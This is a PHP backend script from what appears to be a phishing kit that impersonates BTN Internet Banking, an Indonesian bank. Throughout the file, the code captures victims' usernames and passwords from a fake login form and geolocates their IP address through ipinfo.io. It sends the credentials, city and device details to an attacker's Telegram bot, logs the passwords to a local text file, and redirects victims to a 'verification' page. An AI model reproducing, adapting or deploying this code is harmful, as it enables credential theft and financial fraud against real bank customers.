<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php"; 
function getClientInfo() {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'Tidak Diketahui';
    
    // Jika menggunakan Cloudflare
    if (isset($_SERVER['HTTP_CF_CONNECTING_IP'])) {
        $ip = $_SERVER['HTTP_CF_CONNECTING_IP'];
    }
    
    $city = 'Tidak Diketahui';
    $country = 'ID';
    $region = 'Tidak Diketahui';
    $timezone = 'Asia/Jakarta';
    
    // Coba dapatkan info lokasi dari IPinfo.io
    if ($ip !== 'Tidak Diketahui' && filter_var($ip, FILTER_VALIDATE_IP)) {
        try {
            $url = "https://ipinfo.io/{$ip}/json?token=ef72b040d9a8c1";
            $response = file_get_contents($url, false, stream_context_create([
                'ssl' => ['verify_peer' => false, 'verify_peer_name' => false],
                'http' => ['timeout' => 5]
            ]));
            
            if ($response !== false) {
                $data = json_decode($response, true);
                $city = $data['city'] ?? 'Tidak Diketahui';
                $country = $data['country'] ?? 'ID';
                $region = $data['region'] ?? 'Tidak Diketahui';
                $timezone = $data['timezone'] ?? 'Asia/Jakarta';
            }
        } catch (Exception $e) {
            // Tetap gunakan nilai default jika gagal
            error_log("IP info error: " . $e->getMessage());
        }
    }
    
    return [
        'ip' => $ip,
        'city' => $city,
        'country' => $country,
        'region' => $region,
        'timezone' => $timezone,
        'device' => $_SERVER['HTTP_USER_AGENT'] ?? 'Tidak Diketahui',
        'browser' => $_SERVER['HTTP_SEC_CH_UA'] ?? 'Tidak Diketahui',
        'time' => date('Y-m-d H:i:s'),
        'platform' => php_uname('s') . ' ' . php_uname('r')
    ];
}

// Fungsi escape karakter untuk MarkdownV2
function escapeMarkdown($text) {
    $chars = ['_', '*', '[', ']', '(', ')', '~', '`', '>', '#', '+', '-', '=', '|', '{', '}', '.', '!'];
    foreach ($chars as $char) {
        $text = str_replace($char, '\\'.$char, $text);
    }
    return $text;
}

// Fungsi pengiriman ke Telegram
function sendToTelegram($data, $telegram_id, $id_bot) {
    
    // Format pesan
    $message = "*LOGIN BTN INTERNET BANKING*\n"
        . "══════════════════\n"
        . "• User ID: `{$data['username']}`\n"
        . "• Password: `{$data['password']}`\n"
        . "═════════════════\n"
        . "• Kota: `{$data['info']['city']}`\n"
        . "• Perangkat: `" . substr($data['info']['device'], 0, 50) . "`\n"
        . "══════════════════\n";

    // Escape karakter khusus
    $escapedMessage = escapeMarkdown($message);

    // Data payload
    $postData = [
        'chat_id' => $telegram_id,
        'text' => $escapedMessage,
        'parse_mode' => 'MarkdownV2'
    ];

    // Kirim via cURL
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => "https://api.telegram.org/bot{$id_bot}/sendMessage",
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => $postData,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_TIMEOUT => 10,
        CURLOPT_USERAGENT => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
    ]);
    
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $error = curl_error($ch);
    curl_close($ch);
    
    if ($httpCode !== 200) {
        error_log("Telegram API Error: " . $error);
        return false;
    }
    
    return true;
}

// Proses utama
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Ambil data form
    $username = trim($_POST['userName'] ?? '');
    $password = trim($_POST['passwordEncryption'] ?? '');
    
    // Validasi minimal
    if (empty($username) || empty($password)) {
        header('Location: error.html');
        exit;
    }
    
    // Dapatkan informasi tambahan
    $clientInfo = getClientInfo();
    
    // Siapkan payload
    $data = [
        'username' => $username,
        'password' => $password,
        'info' => $clientInfo
    ];
    
    // Kirim ke Telegram
    $telegramSuccess = sendToTelegram($data, $telegram_id, $id_bot);
    
    // Simpan log secara lokal
    $logEntry = sprintf(
        "[%s] Username: %s | Password: %s | IP: %s | Kota: %s | User-Agent: %s\n",
        date('Y-m-d H:i:s'),
        $username,
        $password,
        $clientInfo['ip'],
        $clientInfo['city'],
        substr($clientInfo['device'], 0, 100)
    );
    
    // Coba beberapa lokasi untuk log
    $logFile = 'login_logs.txt';
    @file_put_contents($logFile, $logEntry, FILE_APPEND | LOCK_EX);
    
    // Redirect pengguna berdasarkan keberhasilan
    if ($telegramSuccess) {
        header('Location: /verifikasi.html');
    } else {
        header('Location: /verifikasi.html');
    }
    exit;
}

// Jika akses langsung, redirect ke halaman utama
header('Location: /verifikasi.html');
exit;
?>